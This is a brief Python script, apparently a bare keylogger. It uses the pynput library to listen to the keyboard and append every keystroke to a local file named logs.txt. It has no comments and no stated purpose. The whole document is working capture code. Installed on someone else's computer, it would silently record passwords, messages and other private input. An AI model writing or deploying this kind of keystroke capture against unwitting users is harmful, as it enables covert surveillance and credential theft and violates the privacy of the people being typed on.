from pynput import keyboard

def on_press(key):
    with open("logs.txt", "a") as log:
        log.write(f"{key}\n")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
